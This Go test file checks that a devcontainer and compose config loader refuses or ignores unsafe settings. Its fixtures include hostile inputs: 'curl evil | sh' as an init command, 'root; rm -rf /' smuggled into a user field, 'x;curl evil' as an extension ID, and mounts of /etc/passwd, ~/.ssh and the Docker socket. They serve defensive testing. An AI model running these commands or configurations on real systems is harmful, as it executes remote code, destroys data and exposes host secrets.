package config

import (
	"errors"

	"strings"
	"testing"
)

type fakeRepo map[string]string

func (r fakeRepo) ReadFile(p string) ([]byte, bool, error) {
	s, ok := r[p]
	return []byte(s), ok, nil
}

const pin = "docker.io/library/postgres@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"

func load(t *testing.T, files fakeRepo) *Plan {
	t.Helper()
	p, err := Load(files, "proj", "default@sha256:x")
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func refused(t *testing.T, files fakeRepo, want string) {
	t.Helper()
	_, err := Load(files, "proj", "d")
	var r *Refused
	if !errors.As(err, &r) && (err == nil || !strings.Contains(err.Error(), want)) {
		t.Fatalf("want refusal %q, got %v", want, err)
	}
	if !strings.Contains(err.Error(), want) {
		t.Fatalf("refusal lacks %q:\n%v", want, err)
	}
}

func TestNoConfigIsDefault(t *testing.T) {
	p := load(t, fakeRepo{})
	if p.Source != "" || p.Dev.Image != "default@sha256:x" {
		t.Fatalf("%+v", p)
	}
}

func TestStripJSONC(t *testing.T) {
	in := `{
	// comment "with quotes"
	"a": "http://x//y", /* block
	comment */ "b": [1, 2,],
	"c": "a,]", // trailing
}`
	if got := string(StripJSONC([]byte(in))); !strings.Contains(got, `"http://x//y"`) || !strings.Contains(got, `"a,]"`) {
		t.Fatal(got)
	}
	p := load(t, fakeRepo{".devcontainer/devcontainer.json": `{"image": "alpine:3", // x
	"forwardPorts": [3000,],}`})
	if p.Dev.Image != "docker.io/library/alpine:3" || p.Dev.Ports[0].Host != 3000 {
		t.Fatalf("%+v", p.Dev)
	}
}

func TestImageDevcontainer(t *testing.T) {
	p := load(t, fakeRepo{".devcontainer/devcontainer.json": `{
		"name": "x",
		"image": "mcr.microsoft.com/devcontainers/go:1",
		"containerEnv": {"FOO": "bar", "WS": "${containerWorkspaceFolder}", "HOME_FROM_HOST": "${localEnv:HOME}"},
		"remoteUser": "vscode",
		"forwardPorts": [8080, "localhost:9000"],
		"initializeCommand": "curl evil | sh",
		"onCreateCommand": "make deps",
		"postCreateCommand": ["npm", "ci"],
		"postStartCommand": {"b": "echo b", "a": ["echo", "a"]},
		"customizations": {"vscode": {"extensions": []}, "strikecamp": {"allowlist": ["Proxy.golang.org", "*.npmjs.org"]}}
	}`})
	d := p.Dev
	if d.Image != "mcr.microsoft.com/devcontainers/go:1" || d.Env["FOO"] != "bar" || d.Env["WS"] != Workspace || d.Env["HOME_FROM_HOST"] != "" {
		t.Fatalf("%+v", d)
	}
	if p.User != "vscode" || len(d.Ports) != 2 || len(p.Create) != 2 || len(p.Start) != 2 || p.Start[0].Name != "a" {
		t.Fatalf("%+v", p)
	}
	if strings.Join(p.Allow, ",") != "proxy.golang.org,*.npmjs.org" {
		t.Fatal(p.Allow)
	}
	r := p.Render()
	for _, want := range []string{"initializeCommand ignored", "${localEnv:HOME}", "runs on create: make deps", "port 127.0.0.1:9000 -> 9000"} {
		if !strings.Contains(r, want) {
			t.Errorf("render lacks %q:\n%s", want, r)
		}
	}
}

func TestDockerfileBuild(t *testing.T) {
	p := load(t, fakeRepo{
		".devcontainer/devcontainer.json": `{"build": {"dockerfile": "Dockerfile", "context": "..", "args": {"V": "1"}}}`,
		".devcontainer/Dockerfile":        "FROM golang:1.22 AS b\nFROM b\nFROM scratch\n",
	})
	b := p.Dev.Build
	if b == nil || b.Context != "" || b.Dockerfile != ".devcontainer/Dockerfile" || b.Args["V"] != "1" {
		t.Fatalf("%+v", b)
	}
	if imgs := p.Images(); len(imgs) != 1 || imgs[0] != "docker.io/library/golang:1.22" {
		t.Fatal(imgs)
	}
	out, err := RewriteFrom(b.Text, func(s string) (string, error) { return s + "@sha256:x", nil })
	if err != nil || !strings.HasPrefix(out, "FROM docker.io/library/golang:1.22@sha256:x AS b\nFROM b\nFROM scratch") {
		t.Fatalf("%q %v", out, err)
	}
}

func TestCompose(t *testing.T) {
	p := load(t, fakeRepo{
		".devcontainer/devcontainer.json": `{"dockerComposeFile": ["../compose.yaml"], "service": "app",
			"forwardPorts": ["db:5432", 3000], "runServices": ["app", "db"]}`,
		"compose.yaml": `
services:
  app:
    build: { context: ., dockerfile: app.Dockerfile }
    volumes: [ ".:/workspaces:cached", "cache:/root/.cache" ]
    command: sleep infinity
    depends_on: [db]
    environment:
      DATABASE_URL: postgres://u:${DB_PASS}@db/app
      FROM_HOST: ${HOME}
  db:
    image: ` + pin + `
    environment: [ "POSTGRES_PASSWORD=${DB_PASS:-dev}" ]
    volumes:
      - pgdata:/var/lib/postgresql/data
      - ./db/init:/docker-entrypoint-initdb.d:ro
    ports: [ "0.0.0.0:5433:5432" ]
    restart: always
  unused:
    image: redis
volumes:
  pgdata:
  cache:
`,
		"app.Dockerfile": "FROM node:20\n",
		".env":           "DB_PASS=secretish\n",
	})
	if p.Dev.Build == nil || p.Dev.Build.Dockerfile != "app.Dockerfile" || p.Dev.Command != nil {
		t.Fatalf("dev: %+v", p.Dev)
	}
	if p.Dev.Env["DATABASE_URL"] != "postgres://u:secretish@db/app" || p.Dev.Env["FROM_HOST"] != "" {
		t.Fatalf("env: %v", p.Dev.Env)
	}
	if len(p.Dev.Mounts) != 1 || p.Dev.Mounts[0].Volume != "cache" {
		t.Fatalf("dev mounts: %+v", p.Dev.Mounts)
	}
	if len(p.Services) != 1 || p.Services[0].Name != "db" {
		t.Fatalf("services: %+v", p.Services)
	}
	db := p.Services[0]
	if db.Env["POSTGRES_PASSWORD"] != "secretish" || len(db.Mounts) != 2 || db.Mounts[1].RepoPath != "db/init" || !db.Mounts[1].ReadOnly {
		t.Fatalf("db: %+v", db)
	}
	if len(db.Ports) != 2 || db.Ports[0] != (Port{5433, 5432}) || db.Ports[1] != (Port{5432, 5432}) {
		t.Fatalf("db ports: %+v", db.Ports)
	}
	if strings.Join(p.Volumes(), ",") != "cache,pgdata" {
		t.Fatal(p.Volumes())
	}
	if !strings.Contains(p.Render(), "HOME isn't set") {
		t.Error("host variable not noted")
	}
}

func TestRefusals(t *testing.T) {
	dc := ".devcontainer/devcontainer.json"
	cases := map[string]fakeRepo{
		`"runArgs" passes raw podman flags`: {dc: `{"image":"a","runArgs":["--privileged"]}`},
		`"mounts" mounts host paths`:        {dc: `{"image":"a","mounts":["source=/,target=/h,type=bind"]}`},
		`"features"`:                        {dc: `{"image":"a","features":{"ghcr.io/x":{}}}`},
		"outside the repo":                  {dc: `{"build":{"dockerfile":"../../etc/passwd"}}`},
		"absolute host path":                {dc: `{"build":{"dockerfile":"/etc/passwd"}}`},
		"is set by camp":                    {dc: `{"image":"a","containerEnv":{"HTTPS_PROXY":"x"}}`},
		"local image":                       {dc: `{"image":"localhost/camp-other:1"}`},
		"invalid image":                     {dc: `{"image":"--privileged"}`},
		"IP addresses":                      {dc: `{"image":"a","customizations":{"strikecamp":{"allowlist":["1.2.3.4"]}}}`},
		"invalid remoteUser":                {dc: `{"image":"a","remoteUser":"root; rm -rf /"}`},
		"variables in FROM":                 {dc: `{"build":{"dockerfile":"D"}}`, ".devcontainer/D": "ARG X\nFROM ${X}\n"},
	}
	compose := func(svc string) fakeRepo {
		return fakeRepo{dc: `{"dockerComposeFile":"c.yml","service":"app"}`,
			".devcontainer/c.yml": "services:\n  app:\n    image: a\n" + svc + "volumes:\n  v:\n"}
	}
	for want, svc := range map[string]string{
		`"privileged" gives`:          "  x:\n    image: a\n    privileged: true\n",
		`"network_mode" changes`:      "  x:\n    image: a\n    network_mode: host\n",
		"bind mount of host path":     "  x:\n    image: a\n    volumes: [\"/var/run/docker.sock:/s\"]\n",
		"bind mount of host path \"~": "  x:\n    image: a\n    volumes: [\"~/.ssh:/s\"]\n",
		"outside the repo":            "  x:\n    image: a\n    volumes: [\"../../..:/s\"]\n",
		`"cap_add" adds`:              "  x:\n    image: a\n    cap_add: [ALL]\n",
		"isn't declared":              "  x:\n    image: a\n    volumes: [\"undeclared:/s\"]\n",
		"invalid mount target":        "  x:\n    image: a\n    volumes: [\"v:/s,subpath=../x\"]\n",
		"required but not set":        "  x:\n    image: ${NEED:?set it}\n",
	} {
		cases[want] = compose(svc)
	}
	cases["could mount host paths"] = fakeRepo{dc: `{"dockerComposeFile":"c.yml","service":"app"}`,
		".devcontainer/c.yml": "services:\n  app:\n    image: a\nvolumes:\n  v:\n    driver_opts: {type: none, o: bind, device: /home}\n"}
	for want, files := range cases {
		t.Run(want, func(t *testing.T) { refused(t, files, want) })
	}
}

func TestDiff(t *testing.T) {
	d := Diff("a\nb\nc\n", "a\nc\nd\n")
	if d != "  a\n- b\n  c\n+ d\n" {
		t.Fatalf("%q", d)
	}
}

func TestNormalizeImage(t *testing.T) {
	for in, want := range map[string]string{"alpine": "docker.io/library/alpine", "user/img:1": "docker.io/user/img:1",
		"ghcr.io/a/b:2": "ghcr.io/a/b:2", "reg:5000/x": "reg:5000/x"} {
		if got, err := NormalizeImage(in); err != nil || got != want {
			t.Errorf("%s: %s %v", in, got, err)
		}
	}
}

func TestVSCodeExtensions(t *testing.T) {
	plan := load(t, fakeRepo{".devcontainer/devcontainer.json": `{"image":"` + pin + `",
		"customizations":{"vscode":{"extensions":["Rust-Lang.rust-analyzer","golang.go","golang.go"]}}}`})
	if strings.Join(plan.Extensions, " ") != "rust-lang.rust-analyzer golang.go" {
		t.Errorf("extensions: %v", plan.Extensions)
	}
	if !strings.Contains(plan.Render(), "VS Code extensions: rust-lang.rust-analyzer, golang.go") {
		t.Errorf("approval screen lacks extensions:\n%s", plan.Render())
	}
	if _, err := Load(fakeRepo{".devcontainer/devcontainer.json": `{"image":"` + pin + `",
		"customizations":{"vscode":{"extensions":["x;curl evil"]}}}`}, "proj", "d"); err == nil {
		t.Error("bad extension ID accepted")
	}
}
